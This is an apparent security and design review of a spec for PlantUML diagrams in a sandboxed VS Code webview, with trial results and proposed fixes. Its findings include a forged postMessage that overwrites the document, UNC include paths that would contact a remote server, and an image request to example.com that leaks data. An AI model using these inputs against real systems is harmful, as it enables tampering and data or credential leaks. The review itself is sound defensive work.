# Spec review: PlantUML diagrams in the formatted view (Phase 1b)

Reviewed on 2026-12-27: `spec.md` with `001 diagrams.md`, `facts.md`, `roast.md`, `brief.md`, against the code on `main` (840b0be).

## Summary and verdict

**Needs changes before Phase 2.** The design holds: the source in place of the drawing, the closed frame, the host as guard of the disk. No finding asks for another design. Three gaps would lead to wrong or unsafe code if the spec were built as it stands (H1 to H3). The rest is missing detail.

| ID | Severity | Finding |
| --- | --- | --- |
| H1 | HIGH | The page accepts messages from the frame as if they came from the host. The frame can replace the document. |
| H2 | HIGH | An error inside an included file is not recognised, and shows as a drawing. |
| H3 | HIGH | An include can name a server (`\\server\share`). The check of the real path would contact it first. |
| M1 | MED | `<C4/...>` and unknown themes write a name from the document into the log. The emoji file is not loaded for `<#green:sunny:>`. |
| M2 | MED | "The frame cannot reach the network" is not true: images from `https:` are allowed there. |
| M3 | MED | Errors without a line, a size limit of 8192 pixels, faulty JSON shown as a drawing, and drawings that cannot be shown. |
| M4 | MED | A short source that does not end exists. After a timeout every later diagram waits too. The thread is perhaps not shared in VS Code. |
| M5 | MED | Nobody decides the ID of an included file. Includes in includes depend on it, and it shows in the message. |
| M6 | MED | The real path of the file is compared with folders whose own real path is not taken. |
| M7 | MED | Clicks, arrow keys and "Select all" do not come out as the rule says. `tableMouse.js` is missing in section 2. |
| M8 | MED | `test/browser/editorPage.ts` is missing in section 2, and its stand-ins make two examples meaningless. |
| M9 | MED | The build does not notice a wrong version of the engine. The place of `diagramResult.ts` contradicts the backlog. |
| L1-L7 | LOW | See below. |

Evidence: "trial" means a script in the scratchpad folder `review/`, run in Playwright's Chromium with the engine 1.2026.10 and the policy of the page. `c.mjs` loads the real `dist/editor.js`.

## HIGH

### H1. The frame can speak as the host

`src/markdownEditorInitScript.js:26` hands every message to the editor: `(event) => editor?.receive(event.data)`. It does not look at the sender. Until now nobody else could send. The new frame can, through `parent.postMessage`.

Trial `c.mjs`: the real page shows "My important document". A sandboxed frame posts `{type: "documentChanged", text: "FORGED BY THE FRAME\n", edit: 0, outside: 1}`. The view shows the forged text. After one typed letter the page posts `webviewChanged` with `FORGED BY THE FRAMEx`, so the host would write it into the document.

This breaks `Diagram.NothingRuns`, "code that runs in the frame reaches neither the page nor VS Code". The spec names no check of the sender in either direction.

Genuine messages come from the window above the page (`index.html:1341` of the webview in VS Code 1.151.1) and in the tests from the page itself (`editorPage.ts`, `window.postMessage`). So "only from the parent" would break the tests; "never from the frame" works in both.

```diff
 **The closed frame.** The engine runs in an `<iframe sandbox="allow-scripts">` that cannot be seen. [...]
+The page and the frame talk over a `MessageChannel` of their own. The page's script drops every window message whose sender is the frame, so the frame cannot pass for the host. The frame takes a port only from its parent.
+The page treats every answer of the frame as untrusted: it checks the types, takes only an answer to the request that is open, and passes `readInclude` on only while a drawing is being made.
```

Proposed example for `Diagram.NothingRuns`:

```diff
 | code that runs in the frame | it reaches neither the page nor VS Code |
+| code in the frame that posts a message of the host, such as `documentChanged` | the text stays as it was |
```

### H2. An error in an included file shows as a drawing

Section 3 recognises an error by the first two texts: the version, and `[From textarea (line N) ]`. In an included file the second text names that file. Trial `a.mjs`, `common/bad.puml` with a faulty line 2:

`PlantUML version ...` / `[From common/bad.puml (line 2) ]` / `[From textarea (line 2) ]` / ... / ` Syntax Error? (Assumed diagram type: sequence)`

The same happens for an include that fails inside an include: `[From miss.puml (line 2) ]`, `cannot include gone.puml`. By the rule of the spec both are drawings: the user sees the green error picture, and "Check" says "No error found."

The number is also that of the included file. "Line 2" alone would send the user to the wrong place. The last `[From ...]` text gives the line in the block.

```diff
-`diagramResult.ts` recognises it by its first two texts: the version of PlantUML, and `[From textarea (line N) ]`.
+`diagramResult.ts` recognises it by its first two texts: the version of PlantUML, and `[From <name> (line N) ]`. `<name>` is `textarea` for the source itself, else the included file. Then one such text follows for each including file, and the last one names the line in the block. The message names this line, and for an error in an included file also the file and its line.
```

Proposed examples for `Diagram.ErrorShown` or `Diagram.IncludeRead`:

```diff
+| line 2 includes `common/bad.puml`, whose line 2 is faulty | source, and "Line 2: common/bad.puml, line 2: Syntax Error? (Assumed diagram type: sequence)" |
+| line 2 includes a file that includes a missing `gone.puml` | source, and a message with "cannot include gone.puml" |
```

### H3. The check of the real path can contact a server

The engine hands the path over as it stands in the source. Trial `e.mjs`: the file loader gets `\\server\share\a.puml`, `//server/share/a.puml`, `C:\Users\x\a.puml`, `file:///c:/a.puml`, `HTTPS://example.com/a.puml`, `style.puml:secret` and `NUL` unchanged.

The spec has one check: the real path must be in one of the folders. To learn the real path, Windows has to open the file. `path.win32.resolve('C:\\docs', '\\\\server\\share\\a.puml')` gives `\\server\share\a.puml`, also with `//`. Asking for its real path connects to that server, and Windows may offer it the user's sign-in. So opening a document from a stranger would tell a server about it, against `Privacy.NoNetworkRequests`. (I tested the path functions, not a connection.)

```diff
-The real path of the file, with links followed, must be in the folder of the document or in the workspace.
+First the text of the path is checked, without touching the disk. Refused are: a path that names a server (`\\` or `//` at the start), a drive or a scheme, or that holds a `:` anywhere, and a path whose `..` lead out of both folders. Only then the host asks for the real path of the file, with links followed. It must be in the real folder of the document or of the workspace, and the host reads the file at this real path.
```

This also refuses alternate streams: `style.puml:secret` was readable in the trial, and its real path lies inside the folder.

```diff
 | `../style.puml` outside of both folders; an absolute path outside | "cannot include" with this name |
+| `\\server\share\a.puml`; `//server/share/a.puml`; `C:a.puml`; `style.puml:other` | "cannot include", and the disk was not asked |
```

The spec should also say whether an absolute path *inside* the folders works. The table only names one outside; the text above refuses both, because `/style.puml` covers the need.

## MED

### M1. Names from the document reach the log, and the emoji file is missed

The spec silences the console of the frame. That does not cover lines that the browser itself writes. For `!include <secret-4711/x>` the engine adds `<script src="secret-4711.min.js">`, the policy blocks it, and the browser logs (trial `a.mjs`):

`Loading the script '.../secret-4711.min.js' violates the following Content Security Policy directive`

The same happens for an unknown theme (`themes.js`) and a missing emoji file. This breaks the planned example of `Privacy.NoDocumentTextInLogs`.

Second problem: the emoji file loads only after a source with `<:`. `<#green:sunny:>` also needs it and fails with "Failed to load emoji.js" (trial `b.mjs`). So does an emoji code in an included file, which the page never searches.

One function solves both. If `PLANTUML_STDLIB_LOADER` is set, the engine asks it for `emoji.js`, `themes.js` and `<name>.min.js` and adds no script. In the trial the blocked line was gone, and the engine asked by itself for `emoji.js`.

```diff
-The emoji file comes in the same way, but only after a source with `<:` in it was found.
+The frame sets `PLANTUML_STDLIB_LOADER`. When the engine asks there for `emoji.js`, the emoji file comes in the same way. Every other name is refused, so the engine never adds a script by itself, which the browser would log with its name.
```

The privacy test must read the browser's own lines too (`page.on('console')`); see M8.

### M2. The frame can reach the network through images

The policy of the page has `img-src data: https:` (`src/pageHtml.ts:38`), and the frame inherits it. Trial `b.mjs`: `new Image().src = 'https://example.com/leak?x=1'` in the frame leaves the page. `fetch` and leaving for another address were blocked.

The engine itself asked for nothing in any source I tried: `<img:https://...>`, `<img src=...>`, `sprite foo https://...`, `!includeurl`, `%load_json("https://...")`. So this is a second wall that the spec believes in but does not have. It matters because the frame holds the text of included files.

A `<meta>` policy in the frame's own HTML can only make the rules stricter, and needs no change in `pageHtml.ts`.

```diff
-The policy of the page also holds in the frame, so the frame cannot reach the network.
+The policy of the page also holds in the frame. The HTML of the frame adds a stricter one without `https:` images: `default-src 'none'; script-src 'nonce-...'; style-src 'unsafe-inline'; img-src data:`. So the frame cannot load anything from the network.
```

### M3. Results that are neither a drawing nor an error with a line

From the trials `a.mjs` and `d.mjs` (400 classes):

| Source | Answer of the engine | What the spec does |
| --- | --- | --- |
| 320 messages; 400 classes | error callback: `java.lang.RuntimeException: Diagram too large for browser rendering: 89x9370 (max 8192; ...)` | the limit is not mentioned; no form for a message without a line |
| `@startsalt`, `{`, `@endsalt` | error callback: `java.lang.IndexOutOfBoundsException` | the same |
| `@startjson` with broken JSON | a picture with only "Your data does not sound like JSON data" | a drawing; "Check" says "No error found." |
| `@startdot`, `@startfiles` | a picture "Diagram not supported by this release of PlantUML" | the same |
| a label with the character U+0008 or U+0000 | SVG that the browser cannot show as an image | a broken image |
| a label with half of a surrogate pair | `encodeURIComponent` throws | not named |

A large diagram is a normal case, because the user wants expressive diagrams. Recommendation: set `maxSvgSize` on purpose, for example 32768, and check that size in Chromium.

```diff
 Errors through the other callback, exceptions, and no answer are errors too.
+They have no line: the message then stands without "Line N:", and the copied text begins with "PlantUML error: ". `java.lang.RuntimeException: ` is left out.
+Two pictures count as errors without a line: one whose only text is "Your data does not sound like ... data", and one that begins with "Diagram not supported by this release of PlantUML".
+An SVG that the browser cannot show as an image is an error too: "The drawing cannot be shown."
+A drawing may be up to 32768 pixels wide or high (`maxSvgSize`).
```

Examples to add to `Diagram.ErrorShown`: broken JSON; a source above the size limit; a label with U+0008.

### M4. A source that does not end, and what follows

Section 4 says "None was found in 58 sources". PlantUML stops its own `!while` loops ("Infinite loop?") and endless procedures ("Fatal parsing error"). These two are not stopped (trial `d.mjs`, page frozen for more than 10 seconds):

- a function that calls itself twice, `!return $f($n-1)+$f($n-1)`, called with 26
- `!$s=$s+$s` written 26 times

Two consequences:

1. **The timeout has no way back.** While the engine is stuck in the frame, every later diagram waits another 10 seconds and then shows an error. The spec should say that the frame is removed and made again after a timeout.
2. **The shared thread should be measured in VS Code.** `facts.md` measured it in Playwright's Chromium. With `--site-per-process` the same sources stopped the page for only 6 ms, the timeout worked, and removing the frame ended the drawing. I found no switch in `main.js` of VS Code 1.151.1 that turns this separation off, but I did not start VS Code. If it holds there, the largest risk of section 4 goes away.

```diff
-- **A source that never ends** would freeze the view, and no time limit can stop it from the page. None was found in 58 sources.
+- **A source that never ends** can be written with functions that call themselves. Where the frame shares the thread of the page, it freezes the view, and no time limit can stop it. Phase 3 measures first whether VS Code runs the frame in a process of its own.
 [...]
-The wait for an answer ends after 10 seconds and then shows an error; this helps only while the engine waits.
+The wait for an answer ends after 10 seconds and then shows an error. The frame is removed, and a new one is made for the next drawing. The source that failed is not drawn again until it changes.
```

### M5. The ID of an included file

The engine wants `ok(id, text)` and hands the ID back as `from` for includes inside this file. The message `include` holds only `id` (of the request) and `text`, and nothing says who makes the file's ID. Three things depend on it:

- **Nested folders.** `common/deep.puml` includes `sub/x.puml`, which includes `y.puml`. This works only if the second ID is `common/sub/x.puml` (trial `a.mjs`, `nested`), not the path in the source.
- **Repeated includes.** The engine skips a file it already has by its ID. `style.puml` and `common/../style.puml` need the same one.
- **What the user copies.** The ID stands in the error picture (`[From common/bad.puml (line 2) ]`). An absolute path would put the user's name and folders on the clipboard for an AI chat.

`from` comes from the frame, so the host must check it like `path`.

```diff
-| `include` | to the page | `id`, and `text` or nothing |
+| `include` | to the page | `id`, and `text` with `file`, or nothing. `file` is the path of the file relative to the document, or with `/` at the start relative to the workspace, never absolute. The engine gets it as the ID, and it comes back as `from`. |
```

A theme is the exception: `!theme mine from themes` asks for `themes/puml-theme-mine.puml`, and includes in its body keep the `from` of the caller.

### M6. Folders behind a link, and folders with a similar name

- `fs.realpathSync.native` for a file opened through a junction gives the target (`<d>\real\style.puml`), while VS Code names the folder `<d>\link` (trial `e.mjs`). If only the file's path is made real, every include in such a workspace fails.
- `<d>\real-secret\s.puml` begins with `<d>\real`. A comparison without the separator lets it through.

The text under H3 covers the first. Add both to the unit tests of section 5, together with upper and lower case.

### M7. Clicks, arrow keys and "Select all"

Trials `cm.mjs` and `cm2.mjs`: the real `tables.js`, `tableMouse.js`, `mouse.js` and `preview.js`, with a stand-in for a drawing of 200 pixels.

- **Click.** By default CodeMirror puts the cursor in front of ` ```plantuml ` for a click in the upper half, and behind the closing fence in the lower half. The rule wants the first line of the source. So the drawing needs a press of its own. `tableMouse.js` makes the selection for the whole view as soon as the document has a table (`tableMouse.js:164`), and swallows some second presses on drawings (`onDrawing`, `:119`). It belongs into section 2. The spec should also say what a double click and a drag that starts on a drawing do.
- **Arrow keys.** With two separate handlers, arrow down from the line above a diagram that is directly followed by a table goes into the table, over the diagram: the handler of the tables takes the key first. `drawnBlocks.js` must look at all drawings and take the nearest one.
- **"Select all".** If a diagram is the first or the last thing in the document, an end of the selection touches it, and it turns into source. The rule says "the drawing stays".

```diff
 | `src/editor/tables.js` | Uses `drawnBlocks.js`. Its behaviour does not change. |
+| `src/editor/tableMouse.js` | Leaves a press on a diagram to `diagrams.js`. |
```

```diff
-Arrow keys go into a drawing instead of over it.
+Arrow keys go into the nearest drawing, table or diagram, instead of over it. One handler knows both.
+A selection from the start to the end of the document leaves every drawing, also at its two ends.
```

### M8. The test page

`test/browser/editorPage.ts` drives every page test and plays the host. Section 2 names `test/support/` and `test/window/` but not `test/browser/`. The file has to answer `needEngine` and `readInclude`, record `copy`, and give access to the frame.

Its stand-ins come in through `addInitScript`, which also runs inside the frame (trial `c.mjs`):

- `acquireVsCodeApi` exists in the frame during tests, so "it does not reach VS Code" cannot be shown there.
- The replaced `console` keeps the frame's lines in the frame's own list. `page.logLines()` does not see them, nor the browser's own lines (M1). The privacy example would pass although a name is logged.
- `localStorage` throws in the frame (`SecurityError`), which hits a page that is opened with kept values.

```diff
-| `test/features/Diagram.feature` (new) with its steps, `Package.feature`, `Privacy.feature`, `test/support/`, `test/window/` | The rules of section 5. |
+| `test/features/Diagram.feature` (new) with its steps, `Package.feature` and `Privacy.feature` with their steps, `test/support/`, `test/window/` | The rules of section 5. |
+| `test/browser/editorPage.ts` | Plays the host for the new messages. Its stand-ins stay out of the frame, and it also reads what the browser logs. |
```

"So tests can replace it" (section 3, Responsibilities) needs a way in: `createMarkdownEditor(place, post, folders)` has none today. `Diagram.TypingGoesOn` needs it, because ten real diagrams are done in 40 to 80 ms, so a test that types meanwhile would depend on luck.

### M9. Build and place of the files

- `checkInstalledEditor` (`scripts/editorBuild.ts`) compares only packages named `@codemirror/` or `@lezer/`. A wrong installed version of `@plantuml/core` would be built in without a word, although section 4 relies on the pinned version. Add `@plantuml/` there and an example to `Package.EditorUpToDate`.
- `src/diagramResult.ts` is used only by the page. The backlog says of such files (`.doc/plans-issues.md`, "Three files of the page ..."): move them to `src/editor/` "when Milestone 2 adds the next file of the page". Either put the new file into `src/editor/` and move the others, or say why not now. In `src/editor/` it needs no entry in `editorBuild.ts` and no example of its own.
- If it stays in `src/` and reads the SVG with `DOMParser`, `npm run test-compile` fails, and probably the webpack build too (not run): `tsconfig.json` has no DOM and leaves out only `src/imageAddress.ts`. Name `tsconfig.json` and `tsconfig.page.json`, or say that the file works on text only.

## LOW

- **L1. The line without `@startuml` is already right.** The engine reports line 2 for `Alice -> Bob: ok`, `this is no plantuml`, and line 1 for an empty block. Subtracting one would be wrong. Proposal: "The line counts from the first line below the fence; the engine already leaves out an `@startuml` that it added." After a line that ends with `\` the engine counts one line too few; accept that.
- **L2. What counts as an include.** `!includesub` and `!theme ... from <folder>` also ask the file loader and will work: name them. `%load_json("data.json")` does not ask it: the value is empty, without an error. Put it under "Not part of this feature".
- **L3. "All 29 diagrams of this repository".** A search for ` ```plantuml ` at the start of a line finds 31 today, 3 of them in this `spec.md`, and one of those is the faulty example in section 3. The test must read Markdown properly (that example is inside a longer fence) and should not name a number.
- **L4. Theme.** VS Code also has two high-contrast themes. Say that each counts as dark or light. Drawings have no background of their own, unless the source sets one.
- **L5. Licence file.** `dist/` is not in Git, so `dist/diagramEngine.LICENSE.txt` must be made by the build. The licence of the engine's package also names OpenIconic, themes and emoji pictures; take it over whole. This joins the open backlog entry about licence notices.
- **L6. The copied text.** The message stands outside the fence, and the source can put text into it: `!assert %false() : "..."` gives `Assertion error : ...` with any signs, also three backticks. Make it one line and replace backticks. The user sees the message before copying, so the risk is small.
- **L7. State diagram in section 6.** Missing: from "Source as code" to "Source with the Check button" (the cursor goes in before the drawing is ready).

## Checked and in order

- Links in the SVG, `<script>` in a label, and embedded `data:` pictures: nothing ran or loaded.
- A file that includes itself, and two that include each other: the drawing ends in a few milliseconds.
- A diagram with a text like `[From textarea (line 3) ]` is not taken for an error.
- The error picture is the same with `dark: true`.
- `webview.localResourceRoots` already holds `dist/`; the host reads the engine itself, so nothing changes there.
- Every diagram block in `.doc/` is drawn, apart from the faulty example of L3.

## Not checked

- Anything inside a running VS Code: the process of the frame, the source of messages, the clipboard, the log files.
- A real connection to a server through an include (H3).
- Folders of remote or virtual workspaces, network drives and cloud drives.
- The size of the package, the licences as such, and how readable the drawings are.
- Whether another window, outside the page, reacts to messages of the frame.

## Notes of the main session (2026-12-27)

No finding is rejected. How each finding of medium severity or higher was checked:

- **H1:** read in `src/markdownEditorInitScript.js:26`. The forged text itself was not tried again.
- **H2, H3, M5:** the trials `a.mjs` and `e.mjs` were run again with the same results.
- **M1:** `a.mjs` run again: the browser logs the names. In VS Code 1.151.1 the engine asks `PLANTUML_STDLIB_LOADER` for `secret-4711.min.js` and `emoji.js`. Handing over the emoji code through this function was not tried.
- **M2:** read in `src/pageHtml.ts:38`. In VS Code the engine draws under the stricter policy of the frame. Whether that policy stops the image request was not measured.
- **M3:** in VS Code 700 messages fail with the limit of 8192 pixels. With `maxSvgSize: 32768` they are drawn, and an image of 90 x 19971 pixels loads. The other rows were not tried again.
- **M4:** measured in VS Code 1.151.1. While the function that does not end ran for 10 seconds, the longest pause of the page was 6 ms. So the frame does not share the thread of the page there. After the frame was removed, a new one had loaded the engine and drawn after 930 ms. 200 messages paused the page for 5 ms. The timeout works, and the first two risks of section 4 are smaller than written. In Playwright's Chromium the thread is shared.
- **M6:** follows from how paths are compared; the trial with the junction was not checked separately.
- **M7:** the end of a selection that touches a block counts: read in `src/editor/tables.js:222`. Clicks and arrow keys were not tried again.
- **M8:** read in `test/browser/editorPage.ts:383-392`.
- **M9:** read in `scripts/editorBuild.ts`, the backlog and `tsconfig.json`.
